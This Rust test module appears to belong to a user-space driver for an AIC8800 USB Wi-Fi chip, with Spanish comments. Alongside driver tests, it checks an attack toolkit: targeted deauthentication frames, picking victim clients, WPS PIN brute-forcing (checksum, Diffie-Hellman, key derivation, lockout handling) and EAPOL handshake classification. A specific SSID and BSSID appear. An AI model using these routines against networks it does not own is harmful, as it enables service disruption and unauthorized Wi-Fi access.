        assert_eq!(MM_RESET_REQ, 0x0000);
        assert_eq!(MM_RESET_CFM, 0x0001);
        assert_eq!(MM_START_REQ, 0x0002);
        assert_eq!(MM_START_CFM, 0x0003);
        assert_eq!(MM_VERSION_REQ, 0x0004);
        assert_eq!(MM_VERSION_CFM, 0x0005);
        assert_eq!(MM_ADD_IF_REQ, 0x0006);
        assert_eq!(MM_ADD_IF_CFM, 0x0007);
        assert_eq!(MM_SET_COEX_REQ, 0x0065);
        assert_eq!(MM_SET_COEX_CFM, 0x0066);
        assert_eq!(MM_SET_RF_CALIB_REQ, 0x0069);
        assert_eq!(MM_SET_RF_CALIB_CFM, 0x006a);
        assert_eq!(MM_GET_MAC_ADDR_REQ, 0x0073);
        assert_eq!(MM_GET_MAC_ADDR_CFM, 0x0074);
        assert_eq!(MM_SET_TXPWR_IDX_LVL_REQ, 0x0077);
        assert_eq!(MM_SET_TXPWR_IDX_LVL_CFM, 0x0078);
        assert_eq!(MM_SET_STACK_START_REQ, 0x007b);
        assert_eq!(MM_SET_STACK_START_CFM, 0x007c);
        assert_eq!(MM_GET_FW_VERSION_REQ, 0x0080);
        assert_eq!(MM_GET_FW_VERSION_CFM, 0x0081);
    }

    #[test]
    fn txpwr_lvl_v3_matches_linux_userconfig_and_union_size() {
        let p = build_txpwr_lvl_v3_params();
        // struct mm_set_txpwr_lvl_req es una union; v4 (95 B) es el mayor.
        // Linux hace kzalloc(sizeof) y copia los 69 B de v3 al inicio.
        assert_eq!(p.len(), 95);
        assert_eq!(p[0], 1); // enable
        // Valores de fw/aic8800D80/aic_userconfig_8800d80.txt (no los
        // defaults C de rwnx_platform.c).
        assert_eq!(&p[1..13], &[18,18,18,18,18,18,18,18,16,16,15,15]);
        assert_eq!(&p[13..23], &[18,18,18,18,16,16,15,15,14,14]);
        assert_eq!(&p[23..35], &[18,18,18,18,16,16,15,15,14,14,13,13]);
        assert_eq!(&p[35..47], &[0x80,0x80,0x80,0x80,18,18,18,18,16,16,15,15]);
        assert_eq!(&p[47..57], &[18,18,18,18,16,16,15,15,14,14]);
        assert_eq!(&p[57..69], &[18,18,18,18,16,16,14,14,13,13,12,12]);
        assert!(p[69..95].iter().all(|&b| b == 0));
    }

    #[test]
    fn start_params_match_linux_mm_start() {
        let p = build_start_params();
        assert_eq!(p.len(), 70);
        // phy_cfg = rwnx_hw->phy.cfg, nunca poblado (rwnx_set_rf_params #if 0).
        assert!(p[0..64].iter().all(|&b| b == 0));
        assert_eq!(&p[64..68], &300u32.to_le_bytes()); // uapsd_timeout
        assert_eq!(&p[68..70], &20u16.to_le_bytes());  // lp_clk_accuracy
    }

    #[test]
    fn coex_params_match_linux_coex_req_0_1() {
        let p = build_coex_params();
        assert_eq!(p.len(), 16);
        assert_eq!(
            p,
            vec![1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]
        );
    }

    #[test]
    fn scanu_39ch_params_match_vendor_capture() {
        let p = build_scanu_39ch_params(0);
        assert_eq!(p.len(), 376);
        // 39 canales: stride 6 (freq u16, band u8, flags u8, tx_power s8, pad).
        assert_eq!(&p[0..2], &2412u16.to_le_bytes());
        assert_eq!(p[2], 0); // 2.4G
        assert_eq!(p[3], 0); // flags
        assert_eq!(p[4], 20); // tx_power vendor
        let last = 38 * 6;
        assert_eq!(&p[last..last + 2], &5825u16.to_le_bytes());
        assert_eq!(p[last + 2], 1); // 5G
        // ssid[0].len=0 (wildcard) @252, bssid wildcard @352, vif @366,
        // chan_cnt @367, ssid_cnt @368, no_cck @369, duration @372=0.
        assert_eq!(p[252], 0);
        assert_eq!(&p[352..358], &[0xff; 6]);
        assert_eq!(p[366], 0);
        assert_eq!(p[367], 39);
        assert_eq!(p[368], 1);
        assert_eq!(p[369], 0);
        assert_eq!(&p[372..376], &0u32.to_le_bytes());
        assert_eq!(build_scanu_39ch_params(3)[366], 3);
    }

    #[test]
    fn monitor_request_matches_linux_channel_layout() {
        // auto_reply=1 fijo (cont.125, campo final de me_config_monitor_req).
        assert_eq!(
            build_monitor_params(2412),
            [0, 0, 0x6c, 0x09, 0x6c, 0x09, 0, 0, 20, 0, 1, 0, 1]
        );
        let five_ghz = build_monitor_params(5180);
        assert_eq!(five_ghz[0], 1);
        assert_eq!(&five_ghz[2..4], &5180u16.to_le_bytes());
    }

    #[test]
    fn cfm_parser_ignores_rx_data_and_checks_cfg_message_length() {
        let mut packet = [0u8; 17];
        packet[2] = 0x11;
        packet[4..6].copy_from_slice(&0x1412u16.to_le_bytes());
        packet[10..12].copy_from_slice(&1u16.to_le_bytes());
        packet[16] = 0x7a;
        assert_eq!(parse_cfg_cfm(&packet), Some((0x1412, vec![0x7a])));

        packet[2] = 0x00;
        assert_eq!(parse_cfg_cfm(&packet), None);
        packet[2] = 0x11;
        packet[10..12].copy_from_slice(&2u16.to_le_bytes());
        assert_eq!(parse_cfg_cfm(&packet), None);
    }

    #[test]
    fn zero_packet_matches_linux_urb_flag_semantics() {
        assert!(!needs_zero_packet(20, 512));
        assert!(needs_zero_packet(512, 512));
        assert!(!needs_zero_packet(0, 512));
        assert!(!needs_zero_packet(512, 0));
    }

    #[test]
    fn aic_txdesc_matches_linux_fullmac_hostdesc_layout() {
        assert_eq!(AIC_TXDESC_LEN, 28);
        let status = AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ;
        let d = build_aic_txdesc(26, 4, 0xFF, status, TXU_CNTRL_MGMT);
        assert_eq!(d.len(), 28);
        assert_eq!(&d[0..2], &26u16.to_le_bytes());      // packet_len
        assert_eq!(&d[2..4], &0u16.to_le_bytes());       // flags_ext
        assert_eq!(&d[4..8], &status.to_le_bytes());     // status_desc_addr
        assert_eq!(&d[8..14], &[0u8; 6]);                // eth_dest_addr
        assert_eq!(&d[14..20], &[0u8; 6]);               // eth_src_addr
        assert_eq!(&d[20..22], &0u16.to_le_bytes());     // ethertype
        assert_eq!(d[22], AIC_HWQ_VO);                   // ac = hw_queue (VO mgmt)
        assert_eq!(d[23], 0xFF);                         // tid
        assert_eq!(d[24], 4);                            // vif_idx
        assert_eq!(d[25], 0xFF);                         // staid
        assert_eq!(&d[26..28], &TXU_CNTRL_MGMT.to_le_bytes());
    }

    #[test]
    fn aic_raw_mgmt_uses_fixed_rate_6m_ofdm_not_1m_cck() {
        // idx 4 = 6 Mbps OFDM, valido en 5 GHz; idx 0 = 1 Mbps CCK, invalido alli.
        assert_eq!(AIC_RATE_6M_20MHZ, 4);
        assert_eq!(AIC_TXSTATUS_FIXED_RATE, 0x4000_0000);
        assert_eq!(AIC_TXSTATUS_NEED_CFM, 0x8000_0000);
    }

    #[test]
    fn wps_tx_status_forces_fixed_6m_on_5ghz() {
        // 2,4 GHz conserva el camino probado: solo NEED_CFM.
        assert_eq!(wps_tx_status(2412, false, true), AIC_TXSTATUS_NEED_CFM);
        // 5 GHz fuerza 6M OFDM para que el firmware no elija CCK (invalido alli).
        assert_eq!(
            wps_tx_status(5260, false, true),
            AIC_TXSTATUS_NEED_CFM | AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ
        );
        // El knob AIC_WPS_DATA_FIXED mantiene su comportamiento (sin CFM).
        assert_eq!(
            wps_tx_status(5260, true, false),
            AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ
        );
    }

    #[test]
    fn aic_data_packet_usb_header_txdesc_frame_pad4() {
        let frame = [0xAA; 26];
        let pkt = build_aic_data_packet(&frame, 4, 0xFF, 0, TXU_CNTRL_MGMT);
        assert_eq!(&pkt[0..2], &60u16.to_le_bytes());    // buf_len incluye usb_header
        assert_eq!(pkt[2], 0x01);                         // data
        assert_eq!(pkt[3], 0);
        assert_eq!(&pkt[4..6], &26u16.to_le_bytes());     // packet_len
        assert_eq!(pkt.len(), 60);                        // 4 + 28 + 26 + pad2
        assert_eq!(&pkt[32..58], &frame);
        assert_eq!(&pkt[58..60], &[0, 0]);
    }

    #[test]
    fn aic_tx_cfm_parses_usb_type_cfg_data_cfm_0x12() {
        let mut p = [0u8; 16];
        p[0] = 8;                 // pkt_len
        p[2] = 0x12;              // USB_TYPE_CFG_DATA_CFM
        p[4..8].copy_from_slice(&1u32.to_le_bytes());  // status tx_done bit
        p[8..12].copy_from_slice(&7u32.to_le_bytes()); // used_idx
        let c = parse_aic_tx_cfm(&p).expect("tx cfm");
        assert!(c.tx_done());
        assert!(!c.acknowledged());
        assert_eq!(c.used_idx, 7);
        // IPC CFM 0x11 no es TX CFM.
        p[2] = 0x11;
        assert_eq!(parse_aic_tx_cfm(&p), None);
    }

    #[test]
    fn aic_deauth_frame_is_26_byte_mgmt_subtype_12() {
        let bssid = [0xd8, 0xa7, 0x56, 0x31, 0xbf, 0x13];
        let f = build_aic_deauth_frame(bssid, [0xff; 6], 7);
        assert_eq!(f.len(), 26);
        assert_eq!(&f[0..2], &0x00C0u16.to_le_bytes());
        assert_eq!(&f[4..10], &[0xff; 6]);
        assert_eq!(&f[10..16], &bssid);
        assert_eq!(&f[16..22], &bssid);
        assert_eq!(&f[24..26], &7u16.to_le_bytes());
        assert_eq!(parse_mac("d8:a7:56:31:bf:13"), Some(bssid));
    }

    #[test]
    fn aic_probe_request_carries_ssid_ie_and_target_bssid() {
        let bssid = [0xd8, 0xa7, 0x56, 0x31, 0xbf, 0x14];
        let f = build_aic_probe_req(bssid, MON_M, b"La Fory 3H");
        assert_eq!(&f[0..2], &0x0040u16.to_le_bytes()); // mgmt probe req
        assert_eq!(&f[4..10], &bssid);                  // DA = AP
        assert_eq!(&f[10..16], &MON_M);                 // SA = monitor vif
        assert_eq!(&f[16..22], &bssid);                 // BSSID
        assert_eq!(f[24], 0);                           // SSID IE
        assert_eq!(f[25], 10);
        assert_eq!(&f[26..36], b"La Fory 3H");
    }

    #[test]
    fn aic_action_frame_is_robust_mgmt_subtype_13() {
        let bssid = [0xd8, 0xa7, 0x56, 0x31, 0xbf, 0x14];
        let f = build_aic_action_frame(bssid, MON_M);
        assert_eq!(&f[0..2], &0x00D0u16.to_le_bytes()); // mgmt action
        assert_eq!(&f[4..10], &bssid);
        assert_eq!(f[24], 0);                            // category: spectrum mgmt
        // El driver marca robust mgmt para action frames (bit 7).
        assert_eq!(TXU_CNTRL_MGMT_ROBUST, 0x80);
    }

    // RSN IE sintetico: version, cipher grupo CCMP, 1 pairwise CCMP, N AKMs, caps.
    fn rsn_ie(akms: &[[u8; 4]], caps: u16) -> Vec<u8> {
        let mut v = vec![0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04];
        v.extend_from_slice(&(akms.len() as u16).to_le_bytes());
        for a in akms { v.extend_from_slice(a); }
        v.extend_from_slice(&caps.to_le_bytes());
        v
    }

    #[test]
    fn rsn_parses_akm_suite_and_caps() {
        let psk = [0x00, 0x0f, 0xac, 0x02];
        let sae = [0x00, 0x0f, 0xac, 0x08];
        let ie = rsn_ie(&[psk], 0);
        assert_eq!(rsn_akms(&ie), vec![2]);
        assert_eq!(rsn_caps(&ie), Some(0));
        // WPA3 puro: SAE + MFPC|MFPR.
        let ie = rsn_ie(&[sae], 0x00c0);
        assert_eq!(rsn_akms(&ie), vec![8]);
        assert_eq!(rsn_caps(&ie), Some(0x00c0));
        // Transicion: ambos AKM.
        let ie = rsn_ie(&[psk, sae], 0x0080);
        assert_eq!(rsn_akms(&ie), vec![2, 8]);
        // IE truncado: no panica y no inventa AKMs.
        assert!(rsn_akms(&ie[..5]).is_empty());
    }

    #[test]
    fn eapol_key_kind_classifies_m1_m2_m3() {
        // Key Info reales: M1=0x008a (ACK), M2=0x010a (MIC), M3=0x13ca (ACK+MIC+Install).
        assert_eq!(eapol_key_kind(0x008a), (true, false, false));
        assert_eq!(eapol_key_kind(0x010a), (false, true, false));
        assert_eq!(eapol_key_kind(0x13ca), (false, false, true));
        // 0x0008 (Key Type) NO convierte un M1 en M3 (bug historico).
        assert_eq!(eapol_key_kind(0x008a | 0x0008), (true, false, false));
    }

    #[test]
    fn pick_targets_tries_up_to_three_in_order() {
        // 1.0.108: sin forzado, hasta 3 candidatos en orden de tramas.
        let cands: Vec<([u8; 6], u32)> = vec![
            ([1, 2, 3, 4, 5, 6], 90),
            ([7, 8, 9, 10, 11, 12], 40),
            ([13, 14, 15, 16, 17, 18], 9),
            ([19, 20, 21, 22, 23, 24], 1),
        ];
        let t = pick_targets(&cands, None);
        assert_eq!(t.len(), 3);
        assert_eq!(t[0].0, [1, 2, 3, 4, 5, 6]);
        assert_eq!(t[2].1, 9);
        // forzado: solo ese, con su contador real si está en la lista
        let t = pick_targets(&cands, Some([7, 8, 9, 10, 11, 12]));
        assert_eq!(t, vec![([7, 8, 9, 10, 11, 12], 40)]);
        // forzado ausente de la lista: contador 0, igualmente se ataca
        let t = pick_targets(&cands, Some([99; 6]));
        assert_eq!(t, vec![([99; 6], 0)]);
        // sin candidatos ni forzado: nada que atacar
        assert!(pick_targets(&[], None).is_empty());
    }

    #[test]
    fn wps_pin_checksum_known_vectors() {
        // Vectores del algoritmo WPS (hostap wps_pin_checksum).
        assert_eq!(wps_pin_checksum(1234567), 0);
        assert_eq!(wps_pin_checksum(1111111), 5);
    }

    #[test]
    fn dh_shared_is_symmetric_and_padded() {
        // mismo secreto por ambos lados (left-pad a 192 como hostap).
        let pa = num_bigint::BigUint::from(12345u32);
        let pb = num_bigint::BigUint::from(67891u32);
        let pub_a = dh_pubkey(&pa);
        let pub_b = dh_pubkey(&pb);
        assert_eq!(dh_shared(&pub_b, &pa), dh_shared(&pub_a, &pb));
        assert_eq!(pub_a.len(), 192);
    }

    #[test]
    fn wps_tlv_roundtrip_and_kdf_len() {
        let mut v = wps_attr(0x104A, &0x0010u16.to_be_bytes());
        v.extend_from_slice(&wps_attr(0x1022, &[1]));
        let parsed = wps_parse_tlvs(&v);
        assert_eq!(parsed.len(), 2);
        assert_eq!(wps_attr_get(&parsed, 0x104A), Some(&[0x00, 0x10][..]));
        assert_eq!(wps_attr_get(&parsed, 0x1022), Some(&[1u8][..]));
        let k = wps_kdf(&[7u8; 32], b"Wi-Fi Easy and Secure Key Derivation", 80);
        assert_eq!(k.len(), 80);
        assert_eq!(k, wps_kdf(&[7u8; 32], b"Wi-Fi Easy and Secure Key Derivation", 80));
    }

    #[test]
    fn wps_assoc_ie_full_has_expected_tags_and_no_104a() {
        let ie = build_wps_assoc_req_ie_full([0x00, 0x1d, 0x43, 0x10, 0x0e, 0x69]);
        assert_eq!(&ie[2..6], &[0x00, 0x50, 0xF2, 0x04]);
        let payload = &ie[6..];
        let mut i = 0usize;
        let mut tags = Vec::new();
        while i + 4 <= payload.len() {
            let tag = u16::from_be_bytes([payload[i], payload[i + 1]]);
            let len = u16::from_be_bytes([payload[i + 2], payload[i + 3]]) as usize;
            tags.push(tag);
            i += 4 + len;
        }
        for expected in [0x1041u16, 0x1044, 0x1047, 0x1054, 0x1011, 0x103C, 0x1008] {
            assert!(tags.contains(&expected), "falta tag 0x{expected:04X}");
        }
        for forbidden in [0x104Au16, 0x103A, 0x1049] {
            assert!(!tags.contains(&forbidden), "no debe haber tag 0x{forbidden:04X}");
        }
    }

    #[test]
    fn wps_assoc_req_ie_is_single_wrapped_enrollee_ie() {
        // hostap wps_build_assoc_req_ie(WPS_REQ_ENROLLEE): DD len 00 50 F2 04
        // + Version(0x104A)=0x10 + Request Type(0x103A)=1 + WFA VendorExt
        // (0x1049, Version2=2.0).
        let ie = build_wps_assoc_req_ie_enrollee();
        assert_eq!(ie, vec![
            0xdd, 0x18, 0x00, 0x50, 0xf2, 0x04,
            0x10, 0x4a, 0x00, 0x01, 0x10,
            0x10, 0x3a, 0x00, 0x01, 0x01,
            0x10, 0x49, 0x00, 0x06, 0x00, 0x37, 0x2a, 0x00, 0x01, 0x20,
        ]);
        assert_eq!(wps_ie_payload(&ie), &ie[2..]);
        assert_eq!(wps_ie_payload(&ie[2..]), &ie[2..]);
        // IE con doble cabecera historica: se pelan ambas.
        let mut twice = vec![0xdd, ie.len() as u8];
        twice.extend_from_slice(&ie);
        assert_eq!(wps_ie_payload(&twice), &ie[2..]);
    }

    #[test]
    fn wps_select_assoc_ie_default_full_vs_std_opt_in() {
        // 1.0.135: por defecto IE completo (asocia OTA); el minimo estandar
        // (Version 0x104A + RequestType 0x103A) solo con AIC_WPS_IE_STD/flag.
        let sta = [0x00, 0x1d, 0x43, 0x10, 0x0e, 0x69];
        let full = select_wps_assoc_ie(false, sta);
        let std = select_wps_assoc_ie(true, sta);
        assert_eq!(full, build_wps_assoc_req_ie_full(sta));
        assert_eq!(std, build_wps_assoc_req_ie_enrollee());
        assert!(!full.windows(2).any(|w| w == [0x10, 0x4a]));
        assert!(std.windows(2).any(|w| w == [0x10, 0x4a]));
        assert!(std.windows(2).any(|w| w == [0x10, 0x3a]));
    }

    #[test]
    fn assoc_req_contains_single_valid_wps_ie() {
        let bssid = [0xd8, 0xa7, 0x56, 0x31, 0xbf, 0x13];
        let sta = [0x00, 0x1d, 0x43, 0x10, 0x0e, 0x69];
        let wps = build_wps_assoc_req_ie_enrollee();
        let f_full = build_aic_assoc_req_wps_ie(bssid, sta, b"La Fory 3H", None, &wps);
        let f_payload = build_aic_assoc_req_wps_ie(bssid, sta, b"La Fory 3H", None, &wps[2..]);
        assert_eq!(&f_full[24..], &f_payload[24..]);
        // Tras la cabecera mgmt (24 B): cap+listen (4 B) y luego IEs.
        let mut i = 28usize;
        let mut wps_ies = 0usize;
        while i + 2 <= f_full.len() {
            let eid = f_full[i];
            let len = f_full[i + 1] as usize;
            let end = i + 2 + len;
            assert!(end <= f_full.len());
            if eid == 221 {
                wps_ies += 1;
                assert_eq!(&f_full[i..end], &wps[..]);
            }
            i = end;
        }
        assert_eq!(wps_ies, 1);
        assert_eq!(i, f_full.len());
    }

    #[test]
    fn seq_ctl_increments_sequence_number_with_fragment_zero() {
        assert_eq!(seq_ctl_for(0x0012), [0x20, 0x01]);
        assert_eq!(seq_ctl_for(0x1000), [0, 0]);
        assert_eq!(seq_ctl_for(0x0fff), [0xf0, 0xff]);
        let sta = [0x00, 0x1d, 0x43, 0x10, 0x0e, 0x69];
        let bssid = [0xd8, 0xa7, 0x56, 0x31, 0xbf, 0x13];
        let f1 = build_aic_eap_frame(bssid, sta, &[2, 1, 0, 5, 1]);
        let f2 = build_aic_eapol_start(bssid, sta);
        for f in [&f1, &f2] {
            assert_eq!(f[22] & 0x0f, 0); // fragmento 0
        }
        let s1 = u16::from_le_bytes([f1[22], f1[23]]) >> 4;
        let s2 = u16::from_le_bytes([f2[22], f2[23]]) >> 4;
        assert_ne!(s1, s2);
    }

#[test]
    fn target_pair_requires_both_directions() {
        assert!(!target_m1_m2_observed(0, 0));
        assert!(!target_m1_m2_observed(0, 1));
        assert!(target_m1_m2_observed(1, 1));
    }

    #[test]
    fn wps_report_confirms_pin_when_m4_m6_even_without_m8() {
        let pin = *b"12345670";
        let rep = WpsAttemptReport { m4: true, m6: true, pin: Some(pin), ..Default::default() };
        assert_eq!(rep.outcome(), PinAttemptOutcome::PinConfirmed(pin));
    }

    #[test]
    fn m2d_only_is_inconclusive_and_not_eap_success() {
        let rep = WpsAttemptReport {
            identity: true,
            m1: true,
            m2d: true,
            ..Default::default()
        };
        assert!(!rep.eap_success);
        let outcome = rep.outcome();
        assert!(
            matches!(&outcome, PinAttemptOutcome::Inconclusive(r) if r.contains("M2D") && r.contains("sin M2")),
            "outcome inesperado: {:?}",
            outcome
        );
    }

    #[test]
    fn m2d_retry_stops_without_m2d_or_budget() {
        let m2d = WpsAttemptReport { m2d: true, ..Default::default() };
        assert!(wps_m2d_retry_should_continue(&m2d, 0, 2));
        assert!(wps_m2d_retry_should_continue(&m2d, 1, 2));
        assert!(!wps_m2d_retry_should_continue(&m2d, 2, 2));
        assert!(!wps_m2d_retry_should_continue(&WpsAttemptReport::default(), 0, 2));
    }

    #[test]
    fn wps_report_rejection_beats_pin_confirmation() {
        let pin = *b"12345670";
        let rep = WpsAttemptReport {
            m4: true,
            m6: true,
            first_half_rejected: Some(CFG_DEV_PWD_AUTH_FAILURE),
            pin: Some(pin),
            ..Default::default()
        };
        assert_eq!(rep.outcome(), PinAttemptOutcome::FirstHalfRejected(CFG_DEV_PWD_AUTH_FAILURE));
    }

    #[test]
    fn inconclusive_retries_same_pin_then_stops_on_lock() {
        let calls = std::cell::Cell::new(0u32);
        let mut attempt = |_retry: u32| {
            let n = calls.get() + 1;
            calls.set(n);
            let rep = WpsAttemptReport {
                inconclusive: Some("M2D config_error=Some(0)".into()),
                ..Default::default()
            };
            let outcome = if n == 2 {
                PinAttemptOutcome::Locked(15)
            } else {
                rep.outcome()
            };
            (rep, outcome)
        };
        let r = retry_inconclusive(&mut attempt, 3, |_, _| true);
        assert_eq!(r.retries, 1);
        assert!(matches!(r.outcome, PinAttemptOutcome::Locked(15)));
    }

    #[test]
    fn inconclusive_retries_max_then_annotates() {
        let calls = std::cell::Cell::new(0u32);
        let mut attempt = |_retry: u32| {
            let n = calls.get() + 1;
            calls.set(n);
            let rep = WpsAttemptReport {
                inconclusive: Some("M2D config_error=Some(0)".into()),
                ..Default::default()
            };
            let outcome = rep.outcome();
            (rep, outcome)
        };
        let r = retry_inconclusive(&mut attempt, 2, |_, _| true);
        assert_eq!(r.retries, 2);
        assert!(matches!(&r.outcome, PinAttemptOutcome::Inconclusive(r) if r.contains("tras 2 reintentos")));
    }

    #[test]
    fn inconclusive_retries_generic_timeout_then_stops() {
        let calls = std::cell::Cell::new(0u32);
        let mut attempt = |_retry: u32| {
            let n = calls.get() + 1;
            calls.set(n);
            let rep = WpsAttemptReport {
                inconclusive: Some("sin M1 (timeout esperando Identity/ventana EAP)".into()),
                ..Default::default()
            };
            let outcome = if n == 2 {
                PinAttemptOutcome::Locked(15)
            } else {
                rep.outcome()
            };
            (rep, outcome)
        };
        let r = retry_inconclusive(&mut attempt, 3, |_, _| true);
        assert_eq!(r.retries, 1);
        assert!(matches!(r.outcome, PinAttemptOutcome::Locked(15)));
    }

    #[test]
    fn inconclusive_no_retry_when_locked() {
        let mut attempt = |_retry: u32| {
            (WpsAttemptReport::default(), PinAttemptOutcome::Locked(15))
        };
        let r = retry_inconclusive(&mut attempt, 3, |_, _| true);
        assert_eq!(r.retries, 0);
        assert!(matches!(r.outcome, PinAttemptOutcome::Locked(15)));
    }

    #[test]
    fn assoc_status_never_downgrades_confirmed_success() {
        // Medido 08:47:38: raw_assoc dio Some(0), luego el refresco de
        // AssocReq recibió status=17 y el resultado final decía
        // assoc=Some(17) (unassociated). Un Some(0) no se degrada.
        let mut s = Some(0);
        keep_assoc_status(&mut s, Some(17));
        assert_eq!(s, Some(0));
        // Si aún no hay éxito, un estado posterior sí se registra.
        let mut f = Some(1);
        keep_assoc_status(&mut f, Some(17));
        assert_eq!(f, Some(17));
        // Y un éxito tardío reemplaza a un estado fallido.
        keep_assoc_status(&mut f, Some(0));
        assert_eq!(f, Some(0));
        // None no borra lo ya registrado.
        keep_assoc_status(&mut f, None);
        assert_eq!(f, Some(0));
    }

    #[test]
    fn auto_gate_does_not_retry_m2d_or_silent_ap() {
        // AP que no responde al inicio WPS (sin Identity/M1/M2D): no se reintenta.
        let silent = WpsAttemptReport::default();
        assert!(!wps_should_retry_inconclusive(&silent));
        // Identity aislada sin M2/M2D: tampoco.
        let ident = WpsAttemptReport { identity: true, ..Default::default() };
        assert!(!wps_should_retry_inconclusive(&ident));
        // M2D: registrador sin sesión; se contesta WSC_ACK y se corta sin retry.
        let m2d = WpsAttemptReport { identity: true, m1: true, m2d: true, ..Default::default() };
        assert!(!wps_should_retry_inconclusive(&m2d));
        // Con participación real (M2/M4/M6/M8) sí se puede reintentar el mismo PIN.
        let m2 = WpsAttemptReport { identity: true, m1: true, m2: true, ..Default::default() };
        assert!(wps_should_retry_inconclusive(&m2));
        let m4 = WpsAttemptReport { m2: true, m3: true, m4: true, ..Default::default() };
        assert!(wps_should_retry_inconclusive(&m4));
        let m6 = WpsAttemptReport { m4: true, m5: true, m6: true, ..Default::default() };
        assert!(wps_should_retry_inconclusive(&m6));
        let m8 = WpsAttemptReport { m6: true, m7: true, m8: true, ..Default::default() };
        assert!(wps_should_retry_inconclusive(&m8));
        // El motivo del intento M2D conserva el token y no es éxito EAP.
        let outcome = m2d.outcome();
        assert!(matches!(&outcome, PinAttemptOutcome::Inconclusive(r) if r.to_lowercase().contains("m2d")));
    }

    #[test]
    fn response_timeout_config_and_clamps() {
        let step = Duration::from_millis(15000);
        assert_eq!(wps_response_timeout(step, None), Duration::from_millis(6000));
        assert_eq!(wps_response_timeout(step, Some(2500)), Duration::from_millis(2500));
        assert_eq!(wps_response_timeout(step, Some(60_000)), step);
        assert_eq!(wps_response_timeout(step, Some(10)), Duration::from_millis(1000));
        assert_eq!(wps_response_timeout(Duration::from_millis(500), Some(6000)), Duration::from_millis(500));
    }
}
